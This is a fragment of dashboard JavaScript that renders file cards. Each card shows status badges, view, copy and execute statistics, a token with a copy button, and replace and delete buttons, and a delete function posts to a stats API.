      icon: '<svg viewBox="0 0 24 24"><path d="M13 2H6a2 2 0 0 0-2 2v16a2 2 0 0 0 2 2h12a2 2 0 0 0 2-2V9z"/><polyline points="13 2 13 9 20 9"/></svg>',
    });
    return;
  }
  document.getElementById('filesGrid').innerHTML = files.map((f, i) => {
    const active   = +f.active;
    const exists   = +f.file_exists;
    const enabled  = +f.stream_enabled !== 0;
    const hasStream = !!(f.stream_path || '').trim();
    let badgeCls, badgeTxt;
    if (!exists) {
      badgeCls = 'badge-missing';
      badgeTxt = t('file_deleted');
    } else if (hasStream && !enabled) {
      badgeCls = 'badge-paused';
      badgeTxt = t('stream_paused');
    } else if (active) {
      badgeCls = 'badge-active';
      badgeTxt = t('badge_file_active');
    } else {
      badgeCls = 'badge-inactive';
      badgeTxt = t('badge_file_expired');
    }
    const exp  = f.expires_at ? f.expires_at.slice(0,16) : '—';
    const conv = f.views > 0 ? Math.round(f.executes / f.views * 100) : 0;
    const tok  = String(f.token).replace(/'/g, '');
    const sp   = String(f.stream_path || '').replace(/'/g, '');
    const ext = (f.file_ext || (f.file_name || '').split('.').pop() || '?').toUpperCase();

    return `
      <div class="file-card tab-item-in" id="fc-${tok}" style="--i:${i}">
        <div class="entity-card-top">
          <div class="entity-icon">${fileExtIcon(ext)}</div>
          <div class="entity-body">
            <div class="file-card-name">${escHtml(f.label || f.file_name || '—')}</div>
            <div class="file-card-size">${fmtBytes(f.file_size)} · ${escHtml(ext)}${IS_ADMIN ? ' · tg: ' + f.tg_id : ''}</div>
          </div>
          <span class="${badgeCls}">${badgeTxt}</span>
        </div>

        <div class="file-stats">
          <div class="file-stat-item"><span class="file-stat-val ev-view">${f.views}</span><span class="file-stat-lbl">${escHtml(t('stat_views'))}</span></div>
          <div class="file-stat-item"><span class="file-stat-val ev-copy">${f.copies}</span><span class="file-stat-lbl">${escHtml(t('stat_copies'))}</span></div>
          <div class="file-stat-item"><span class="file-stat-val ev-execute">${f.executes}</span><span class="file-stat-lbl">${escHtml(t('stat_exec'))}</span></div>
          <div class="file-stat-item"><span class="file-stat-val" style="color:${conv>=20?'#7a9a7a':'#666'}">${conv}%</span><span class="file-stat-lbl">${escHtml(t('stat_conv'))}</span></div>
        </div>

        <div class="file-token">
          <span class="file-token-text">${tok}</span>
          <button class="copy-btn" onclick="copyToken(this,'${tok}')">${escHtml(t('copy'))}</button>
        </div>

        ${sp
          ? streamSettingsBtnHtml(tok)
          : `<div class="dash-muted" style="margin-top:8px;font-size:11px">${escHtml(t('no_stream_hint'))}</div>`}

        <div class="file-expires">
          <svg width="11" height="11" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round"><circle cx="12" cy="12" r="10"/><polyline points="12 6 12 12 16 14"/></svg>
          ${escHtml(t('sub_until', { date: exp }))}
        </div>

        <div class="file-card-actions">
          <button class="btn-replace" onclick="openReplaceModal('${tok}','${f.tg_id}')">
            <svg width="11" height="11" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2.2" stroke-linecap="round"><polyline points="1 4 1 10 7 10"/><path d="M3.51 15a9 9 0 1 0 .49-3.5"/></svg>
            ${escHtml(t('replace'))}
          </button>
          <button class="btn-delete" onclick="deleteFile('${tok}')">
            <svg width="11" height="11" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2.2" stroke-linecap="round"><polyline points="3 6 5 6 21 6"/><path d="M19 6l-1 14a2 2 0 0 1-2 2H8a2 2 0 0 1-2-2L5 6"/><path d="M10 11v6"/><path d="M14 11v6"/><path d="M9 6V4h6v2"/></svg>
            ${escHtml(t('delete'))}
          </button>
        </div>
      </div>`;
  }).join('');
}
async function deleteFile(token) {
  openConfirmModal(
    t('delete_file_title'),
    t('confirm_delete_file'),
    async () => {
  const fd = new FormData();
  fd.append('action', 'delete');
  fd.append('token',  token);
  const res  = await fetch(STATS_API, { method:'POST', body:fd, ...FETCH_OPTS });
  const data = await res.json();
  if (data.ok) {
    const card = document.getElementById('fc-' + token);
    if (card) card.remove();
    const cnt = document.getElementById('cntFiles');
    cnt.textContent = Math.max(0, parseInt(cnt.textContent) - 1);
    loadFiles();
    loadStreams();
  } else {
    alert(t('error') + ': ' + (data.error || 'unknown'));
  }
    },
    t('delete_confirm')
  );
}
